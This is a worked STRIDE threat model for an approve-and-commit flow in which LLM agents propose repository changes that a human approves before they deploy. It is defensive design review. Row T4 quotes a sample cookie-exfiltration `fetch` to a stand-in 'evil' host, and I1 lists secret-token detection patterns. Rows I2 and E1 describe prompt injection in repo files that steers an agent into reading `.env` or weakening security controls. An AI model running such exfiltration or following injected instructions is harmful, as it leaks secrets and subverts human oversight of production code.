# Worked example: STRIDE threat model for Approve → commit

Shows what a good threat-model entry looks like for `docs/security/threat-model.md`. It is a
design review: nothing here is executed. Flow under review is `docs/05-agent-console.md` §4
(`POST /api/console/proposals/:id/approve`).

## 1. Scope and data flow

```
Admin browser ──(1) POST /api/console/proposals/:id/approve  [session cookie, Origin]──▶ approve fn (Netlify Function, sync, 60 s)
approve fn ──(2) read proposals/<id> (strong)──▶ Netlify Blobs
approve fn ──(3) GET ref, POST trees, POST commits, PATCH ref force:false  [GITHUB_TOKEN]──▶ GitHub REST
approve fn ──(4) write proposals/<id> status + audit/<date>/<id>──▶ Netlify Blobs
GitHub main ──(5) push webhook──▶ Netlify build ──▶ production deploy
```

Trust boundaries: browser ↔ function (internet), function ↔ Blobs, function ↔ GitHub, GitHub ↔
Netlify build. The proposal content was written by an LLM that read untrusted repo files, so the
**proposal itself is untrusted input** even though it sits in our own Blobs store
(OWASP LLM01 indirect injection, LLM06 excessive agency).

Assets: `GITHUB_TOKEN` (write to the repo = write to production), `CONSOLE_SESSION_SECRET`,
`CONSOLE_PASSWORD_HASH`, integrity of `main`, the build pipeline, the audit log.

## 2. STRIDE table

| # | STRIDE | Threat (concrete scenario) | Control (existing in docs/05 or proposed) | Residual / status |
|---|---|---|---|---|
| S1 | Spoofing | Attacker without a session calls `/approve` directly. | Session = HMAC-signed cookie checked first; 401 otherwise. Login: scrypt hash, constant-time compare (see `password-gate.mts`). | Low. |
| S2 | Spoofing | Password guessing against `/api/console/login`. | docs/05 asks 5 tries / 15 min per IP. **Gap:** Netlify `config.rateLimit` windows max out at 180 s (Netlify rate-limiting doc), so a 15-min lockout needs a Blobs counter keyed by IP, updated with `onlyIfMatch` (see netlify-engineer `blobs-atomic-counter.mts`). Use both: `rateLimit` 5/60 s + Blobs lockout. | Should fix (record as decision). |
| S3 | Spoofing | Background job runner `/api/console/jobs/run` called from the internet to inject a proposal. | Accepts only `JOB_RUNNER_SECRET` header, compared in constant time; never a browser cookie. | Low. |
| T1 | Tampering | CSRF: a page the admin visits auto-POSTs to `/approve`. | `SameSite=Strict` cookie **and** `Origin`/`Sec-Fetch-Site` must equal the site origin on every state change. | Low. |
| T2 | Tampering | Proposal writes `.github/workflows/x.yml`, `netlify.toml`, `netlify/functions/*`, `package.json` (postinstall), `.claude/agents/*` → code execution in CI/build or secret exfiltration. | Path allow-list at propose **and** approve time (`path-allowlist.mts`): deny wins, case-insensitive deny, strict charset, no dot segments, mode `100644` only. PAT has **no Workflows** permission (GitHub lists workflow-file writes under the separate "Workflows" permission). | Low if both layers hold. |
| T3 | Tampering | Symlink/submodule smuggling: tree entry mode `120000` "src/x" → `../.github`, or write through an existing symlinked dir. | Validator rejects any mode other than `100644` and any path whose parent is a symlink in the base tree (approve fn reads base tree once). | Low. |
| T4 | Tampering | Allowed path, malicious content: `src/main.ts` adds `fetch("https://evil/…", {body: document.cookie})`, or `public/` adds a script. | Human review is the control. UI renders the diff as **escaped text** and highlights new URLs, `fetch(`, `<script`, `eval`. CSP `connect-src` allow-list blocks the exfil fetch at runtime; cookie is `HttpOnly`. CI secret grep on `dist/`. | Medium: relies on the human. Recommend PR mode + required CI for anything under `src/`. |
| T5 | Tampering | Race: approve twice concurrently (double click, two tabs) → two commits; or proposal edited between review and approve. | Status transition `pending → committing` written with `onlyIfMatch: <etag read in step 2>`; the loser gets `modified:false` → 409. Approve request carries the proposal **content hash** the admin saw; mismatch → 409. `PATCH ref force:false` rejects non-fast-forward. | **Gap:** docs/05 says "refuse if status isn't pending" but a read-then-write check is not atomic. Should fix. |
| T6 | Tampering | `main` moved since the proposal (`headSha ≠ baseSha`): commit silently reverts someone else's change in a touched file. | docs/05 §4.1: 409 "repo moved, regenerate" if any proposed file changed since `baseSha`. | Low. |
| R1 | Repudiation | Admin denies approving a harmful commit; or an attacker with a stolen cookie approves. | Audit record per approval (time, agent, proposal id, content hash, commit SHA, request id, IP); commit trailers `Agent:`, `Proposal:`, `Approved-by:`. Audit key written with `onlyIfNew` so entries cannot be overwritten by the app. | Low. Logs never include cookie, token, or file bodies. |
| I1 | Information disclosure | `GITHUB_TOKEN`/`ANTHROPIC_API_KEY` leak via bundle, logs, error bodies, or a proposal that prints `process.env`. | Secrets only in Netlify env vars, marked secret, Functions scope; secret scanning on build output; `check:secrets` greps `dist/` in the Netlify build command; functions return generic errors; content scan rejects `sk-ant-`, `github_pat_`, `ghp_`, private-key headers. Agents cannot edit `netlify/**`, so cannot add code that reads env vars server-side. | Low. |
| I2 | Information disclosure | Agent asked (via injected file text) to `read_file(".env")` and paste it into a proposal / chat. | `read_file` deny list (`.env*`, secret patterns, >200 KB); nothing secret is in the repo in the first place. | Low. |
| D1 | Denial of service | Flood `/approve` or chat to burn GitHub API quota or Claude spend. | `config.rateLimit` (approve 5/min, chat 20/min); daily spend ceiling in Blobs; max 20 files / 200 KB each. | Low. |
| D2 | Denial of service | Huge proposal stalls the 60 s sync limit mid-commit. | Size caps; commit is atomic (tree + commit + ref), so a timeout before `PATCH ref` leaves `main` untouched; the proposal stays `committing` with a timestamp and is retried idempotently. | Low. |
| E1 | Elevation of privilege | Prompt injection in a repo file makes an agent propose a change that weakens security (e.g. edits the allow-list in `src/`, or removes the CSP check). | Security-relevant code lives under `netlify/**` (not writable by agents). Agents only propose; approval is a human click. OWASP LLM06: minimal tools, no auto-execution, complete mediation on the server. | Low. |
| E2 | Elevation of privilege | Stolen PAT used outside Manna. | Fine-grained PAT, one repo, Contents R/W only, expiry ≤ 90 days, revoke + rotate runbook. | Medium (inherent to a bearer token). Consider a GitHub App later. |

## 3. Findings for the owner (review format)

- **Should fix — T5 approve race.** Failure: two approve requests both read `pending` and both
  commit. Fix: compare-and-set the status with `store.set(key, next, { onlyIfMatch: etag })`
  and require the proposal content hash in the request body.
- **Should fix — S2 login lockout window.** Failure: a `rateLimit` of 5 per 180 s still allows
  ~2,400 guesses/day/IP. Fix: Blobs failure counter per IP with exponential lockout, plus the
  Netlify rate limit as a first layer.
- **Nit — T4.** Add a "touches `src/**/*.ts` with new network calls" banner in the diff view.

Sign-off: not yet. Re-review after T5 and S2 are fixed.

## Sources used
- OWASP LLM01:2025 and LLM06:2025 (see `../docs/owasp-llm-prompt-injection-excessive-agency.md`)
- OWASP REST Security cheat sheet: workflow state validation, 429, generic errors, audit logs
- GitHub "Permissions required for fine-grained personal access tokens" (Contents vs Workflows)
- Netlify rate limiting (180 s max window) and Blobs conditional writes (netlify-engineer knowledge)
